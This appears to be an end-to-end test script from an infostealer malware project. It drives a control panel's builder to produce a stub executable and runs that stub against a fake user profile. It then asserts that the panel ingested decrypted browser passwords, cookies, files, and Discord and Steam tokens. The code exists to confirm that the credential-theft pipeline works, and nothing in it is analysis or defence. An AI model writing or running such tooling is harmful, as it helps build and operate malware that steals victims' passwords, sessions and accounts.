# e2e_test.py — end-to-end check: builder -> built stub -> upload -> panel rows.
# Runs against a locally started panel on 127.0.0.1:8098 with a throwaway profile.
import json
import os
import shutil
import sqlite3
import subprocess
import sys
import time

import requests

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
BASE = "http://127.0.0.1:8098"
FIX = os.path.join(ROOT, "panel", "testenv")


def make_fixture():
    r = subprocess.run([sys.executable, os.path.join(HERE, "make_v10_fixture.py")],
                       capture_output=True, text=True)
    if r.returncode != 0:
        raise RuntimeError(r.stdout + r.stderr)
    return FIX


def wait_up(timeout=15):
    t0 = time.time()
    while time.time() - t0 < timeout:
        try:
            requests.get(BASE + "/api/user", timeout=1)
            return True
        except Exception:
            time.sleep(0.3)
    return False


def main():
    make_fixture()
    srv = subprocess.Popen([sys.executable, os.path.join(HERE, "server.py"), "8098"],
                           cwd=ROOT, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    try:
        assert wait_up(), "panel did not start"
        s = requests.Session()
        r = s.post(BASE + "/api/user", json={"action": "login", "name_account": "admin",
                                             "password": "admin"}, timeout=5)
        assert r.ok and r.json().get("session_type") == "owner", r.text

        r = s.post(BASE + "/api/builder", json={"action": "create"}, timeout=60)
        j = r.json()
        print("[*] builder:", json.dumps(j, ensure_ascii=False)[:220])
        fn = j["profiles"][0]["url_download"].rsplit("/", 1)[-1]

        exe = os.path.join(FIX, "build.exe")
        r = s.get(BASE + "/api/download/build/" + fn, timeout=60)
        assert r.ok and len(r.content) > 40000, (r.status_code, len(r.content))
        open(exe, "wb").write(r.content)
        print("[*] build downloaded:", fn, len(r.content), "bytes")

        env = dict(os.environ)
        env.update({"APPDATA": os.path.join(FIX, "Roaming"),
                    "LOCALAPPDATA": os.path.join(FIX, "Local"),
                    "USERPROFILE": os.path.join(FIX, "User"),
                    "VIDAR_NO_REMOVABLE": "1",
                    "VIDAR_STEAM_DIR": os.path.join(FIX, "Local", "Steam")})
        run = subprocess.run([exe, "--puiyxdrpf9"], env=env, capture_output=True,
                             text=True, timeout=120)
        print("[*] stub output:")
        print(run.stdout.strip())

        logs = s.post(BASE + "/api/logs/list", json={"action": "list", "page": 1, "per_page": 50},
                      timeout=10).json()
        total = logs.get("total")
        rows = sorted(logs.get("items", []), key=lambda x: x["id"])[-1:]
        print("[*] logs total:", total, "ingested:", len(rows))
        assert rows, "no log arrived"

        lid = rows[0]["id"]
        pw = s.post(BASE + "/api/logs/passwords", json={"action": "list", "log_id": lid},
                    timeout=10).json()
        cookies = s.post(BASE + "/api/logs/cookies", json={"action": "list", "log_id": lid},
                         timeout=10).json()
        files = s.post(BASE + "/api/logs/files", json={"action": "list", "log_id": lid},
                       timeout=10).json()
        print("[*] log", lid, "passwords", pw.get("total"), "cookies", cookies.get("total"),
              "files", files.get("total"))
        assert pw.get("total", 0) >= 1 and cookies.get("total", 0) >= 1, "tables not parsed"
        pwd = pw["items"][0].get("password", "")
        print("[*] decrypted password:", pwd)
        assert "v10-secret" in pwd, "v10 value not decrypted"

        dc = s.post(BASE + "/api/logs/tokens", json={"action": "discord_list"}, timeout=10).json()
        st = s.post(BASE + "/api/logs/tokens", json={"action": "steam_list"}, timeout=10).json()
        print("[*] discord tokens:", dc.get("total"), "steam tokens:", st.get("total"))
        assert dc.get("total", 0) >= 1 and st.get("total", 0) >= 1, "discord/steam tokens missing"

        stats = s.post(BASE + "/api/logs/stats", json={"action": "get"}, timeout=10).json()
        print("[*] stats totals:", stats["data"]["totals"])
        print("\nE2E OK")
        return 0
    finally:
        srv.terminate()


if __name__ == "__main__":
    sys.exit(main())
